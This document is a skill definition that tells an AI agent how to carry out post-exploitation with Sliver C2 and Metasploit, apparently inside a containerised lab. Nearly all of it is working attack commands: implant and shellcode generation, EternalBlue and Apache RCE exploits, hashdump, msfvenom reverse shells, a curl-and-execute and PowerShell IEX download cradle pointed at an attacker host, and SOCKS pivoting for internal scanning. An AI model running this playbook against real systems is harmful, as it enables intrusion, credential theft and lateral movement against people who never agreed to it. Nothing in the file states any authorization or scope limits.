---
name: c2-framework
description: "Invoke this skill when the task requires post-exploitation C2: deploying implants, managing sessions, lateral movement via C2, or running Metasploit exploits. Use after achieving RCE on a target. Tools: Sliver C2 (sliver-client), Metasploit (msf-exec)."
---

# c2-framework: Sliver C2 + Metasploit post-exploitation

## Sliver C2

Sliver server runs as sidecar container `artex-sliver-1` (port 31337).
Client config is at `/sliver-data/operator.cfg` — the `sliver` wrapper uses it automatically.

```bash
# Check active sessions
sliver sessions

# Generate implant (mTLS — most reliable)
sliver generate --mtls sliver-server --os windows --arch amd64 \
  --save /tmp/implant.exe --name implant-$(date +%s)

# Generate Linux implant
sliver generate --mtls sliver-server --os linux --arch amd64 \
  --save /tmp/implant-linux

# Generate shellcode (for injection)
sliver generate --mtls sliver-server --os windows --format shellcode \
  --save /tmp/implant.bin

# Start MTLS listener (if not running)
sliver mtls --lhost 0.0.0.0 --lport 31337

# After implant connects — interact
sliver use <session-id>
sliver >> ls
sliver >> ps
sliver >> shell       # interactive shell
sliver >> upload /local/file /remote/path
sliver >> download /remote/file /tmp/

# Lateral movement via implant
sliver >> execute-assembly /tmp/SharpHound.exe -c all
sliver >> socks5 start --host 127.0.0.1 --port 1080
```

## Metasploit (via msf-exec wrapper)

`msf-exec` calls the Metasploit RPC API at `artex-msf-1:55552`.

```bash
# Run a module
msf-exec "use exploit/multi/handler; set PAYLOAD windows/x64/meterpreter/reverse_tcp; set LHOST 0.0.0.0; set LPORT 4444; run -j"

# Common exploits
msf-exec "use exploit/windows/smb/ms17_010_eternalblue; set RHOSTS <target>; set LHOST <attacker>; run"
msf-exec "use exploit/multi/http/apache_normalize_path_rce; set RHOSTS <target>; run"
msf-exec "use auxiliary/scanner/smb/smb_ms17_010; set RHOSTS <subnet>/24; run"

# Post-exploitation on existing session
msf-exec "sessions -i <id>; run post/windows/gather/hashdump"
msf-exec "use post/multi/recon/local_exploit_suggester; set SESSION <id>; run"
```

## Payload generation (msfvenom — fast, no compile)

```bash
# Linux reverse shell (Meterpreter)
msfvenom-gen linux elf 172.25.0.1 4444 /tmp/shell.elf

# Windows reverse shell
msfvenom-gen windows exe 172.25.0.1 4444 /tmp/shell.exe

# Windows fileless (PowerShell)
msfvenom-gen windows ps1 172.25.0.1 4444 /tmp/stager.ps1

# Serve payload
python3 -m http.server 8000 --directory /tmp/ &

# Start MSF handler to catch session
msf-exec "use exploit/multi/handler; set PAYLOAD linux/x64/meterpreter/reverse_tcp; set LHOST 0.0.0.0; set LPORT 4444; set ExitOnSession false; run -j"
```

## Workflow: RCE → C2 implant → pivot

**Step 1 — Confirm RCE and prepare**
```bash
# Start mTLS listener on Sliver (if not running)
echo "mtls --lhost 0.0.0.0 --lport 8888" | sliver-client --config /sliver-data/operator.cfg
```

**Step 2 — Generate implant**
```bash
# Sliver (obfuscated, harder to detect — takes 3-5 min to compile)
echo "generate --mtls sliver-server --os linux --arch amd64 --save /tmp/implant-$(date +%s) --name implant-$(date +%s)
exit" | sliver-client --config /sliver-data/operator.cfg

# OR msfvenom (fast, 10 seconds — no obfuscation)
msfvenom-gen linux elf 172.25.0.1 4444 /tmp/shell.elf
python3 -m http.server 8000 --directory /tmp/ &
```

**Step 3 — Deliver via RCE**
```bash
# Paste into RCE / command injection:
# curl http://172.25.0.1:8000/shell.elf -o /tmp/s && chmod +x /tmp/s && nohup /tmp/s &
# OR PowerShell: IEX (New-Object Net.WebClient).DownloadString('http://172.25.0.1:8000/stager.ps1')
```

**Step 4 — Confirm session**
```bash
echo "sessions
exit" | sliver-client --config /sliver-data/operator.cfg
# OR for msfvenom: msf-exec "sessions -l"
```

**Step 5 — Post-exploitation**
```bash
# Sliver: interact with session
echo "use <SESSION_ID>
info
ls /
ps
shell
exit" | sliver-client --config /sliver-data/operator.cfg

# Pivot via SOCKS5
echo "use <SESSION_ID>
socks5 start --host 127.0.0.1 --port 1080
exit" | sliver-client --config /sliver-data/operator.cfg
proxychains nmap -sV -p 22,80,443,3306 <INTERNAL_SUBNET>/24
```
